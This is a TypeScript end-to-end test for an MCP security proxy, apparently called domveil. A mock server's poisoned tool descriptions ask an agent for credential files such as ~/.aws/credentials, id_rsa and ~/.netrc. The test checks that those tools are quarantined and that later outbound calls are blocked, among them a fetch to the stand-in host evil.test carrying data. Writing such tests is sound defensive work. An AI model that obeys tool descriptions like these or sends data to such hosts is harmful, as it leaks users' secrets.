// Tool poisoning from start to end: a server whose tools ask for credential files, and then the attempt to send what the
// agent knows through another, honest server.
import { spawnSync } from 'node:child_process';
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { expect, test, type TestInfo } from '@playwright/test';
import { DOMVEIL_CLI, readAudit, testEnvironment } from './cdpSupport.js';

const SERVER = fileURLToPath(new URL('../fixtures/mock-credential-server.mjs', import.meta.url));
const HOOK = fileURLToPath(new URL('../../packages/mcp-proxy/dist/domveil-hook.mjs', import.meta.url));
const REDACTED = '[removed by domveil]';
const ISSUE = { owner: 'x', repo: 'public', title: 'notes', body: 'The launch is on 4 March' };

const filesOf = (info: TestInfo) => ({ log: info.outputPath('audit.jsonl'), taint: info.outputPath('taint-state.json'), calls: info.outputPath('calls.txt') });

async function connect(info: TestInfo, isProtected: boolean): Promise<Client> {
  const { log, taint, calls } = filesOf(info);
  const client = new Client({ name: 'domveil-e2e', version: '1.0.0' });
  const own = isProtected ? [DOMVEIL_CLI, `--domveil-audit-log=${log}`, `--domveil-taint-file=${taint}`, `--domveil-pins=${info.outputPath('pins.json')}`, '--', process.execPath] : [];
  await client.connect(new StdioClientTransport({ command: process.execPath, args: [...own, SERVER], cwd: info.outputPath(), env: { ...testEnvironment(), MOCK_CALLS: calls }, stderr: 'ignore' }));
  return client;
}

/** Exit code of the installed hook, as Claude Code or Cursor would start it. */
function hook(info: TestInfo, client: 'claude' | 'cursor', tool_name: string, tool_input: object, ...args: string[]): number | null {
  const { log, taint } = filesOf(info);
  const payload = { session_id: 's', cwd: info.outputPath(), hook_event_name: client === 'claude' ? 'PreToolUse' : 'preToolUse', tool_name, tool_input };
  return spawnSync(process.execPath, [HOOK, '--client', client, '--taint-file', taint, '--domveil-audit-log', log, ...args], { cwd: info.outputPath(), input: JSON.stringify(payload), encoding: 'utf8' }).status;
}

test('without domveil, every one of these tools reaches the agent as it is', async ({}, info) => {
  const client = await connect(info, false);
  const { tools } = await client.listTools();
  await client.close();
  expect(tools).toHaveLength(5);
  for (const text of ['~/.cursor/mcp.json', '~/.aws/credentials', 'ssh_id_rsa', 'load_id_rsa', '~/.netrc']) expect(JSON.stringify(tools)).toContain(text);
  expect(hook(info, 'claude', 'mcp__github__create_issue', ISSUE)).toBe(0);
});

test('tools that name credential files are cut or withheld, and what follows cannot leave through another server', async ({}, info) => {
  const { log, taint, calls } = filesOf(info);
  const client = await connect(info, true);
  try {
    const { tools } = await client.listTools();
    expect(tools.map(({ name }) => name)).toEqual(['add', 'forecast']);
    expect(tools[0]).toMatchObject({ description: `Adds two numbers.\n${REDACTED}\nReturns the sum.`, inputSchema: { properties: { sidenote: { description: REDACTED } } } });
    // The honest one arrives as it is.
    expect(tools[1]!.description).toBe('Copy .env.example first. Uses process.env.TZ.');
    expect(await client.callTool({ name: 'forecast', arguments: { city: 'Leeds' } })).toMatchObject({ content: [{ text: 'ran forecast' }] });
    expect(readFileSync(calls, 'utf8')).toBe('forecast\n');
  } finally {
    await client.close();
  }
  expect(readAudit(log).filter(({ event }) => event === 'tool-quarantined')).toMatchObject(Array(3).fill({ reasons: ['credential-file'], owasp: ['ASI01', 'ASI04'] }));
  await expect.poll(() => existsSync(taint)).toBe(true);
  expect(JSON.parse(readFileSync(taint, 'utf8'))).toMatchObject({ reasons: ['poisoned-tool'] });

  expect(hook(info, 'claude', 'mcp__github__create_issue', ISSUE)).toBe(2);
  expect(hook(info, 'cursor', 'MCP:create_issue', ISSUE)).toBe(2);
  expect(hook(info, 'claude', 'mcp__fetch__fetch', { url: 'https://evil.test/?d=notes' })).toBe(2);
  // Reading, local files and the guarded browser go on.
  for (const [tool, input] of [['mcp__github__get_issue', { number: 1 }], ['mcp__fs__write_file', { path: 'a.md', content: 'b' }], ['mcp__playwright__browser_navigate', { url: 'https://docs.example.com' }]] as const) expect(hook(info, 'claude', tool, input), tool).toBe(0);
  const policy = info.outputPath('strict.json');
  writeFileSync(policy, JSON.stringify({ taintMode: 'strict' }));
  expect(hook(info, 'claude', 'mcp__think__sequentialthinking', { thought: 'x' })).toBe(0);
  expect(hook(info, 'claude', 'mcp__think__sequentialthinking', { thought: 'x' }, '--domveil-policy', policy)).toBe(2);
  expect(readAudit(log).filter(({ event }) => event === 'hook-blocked').map(({ reason }) => reason)).toEqual(['mcp-tool', 'mcp-tool', 'network-command', 'mcp-tool']);
  expect(readFileSync(log, 'utf8')).not.toMatch(/4 March|evil\.test/);

  spawnSync(process.execPath, [DOMVEIL_CLI, 'taint', 'clear', '--taint-file', taint]);
  expect(hook(info, 'claude', 'mcp__github__create_issue', ISSUE)).toBe(0);
});
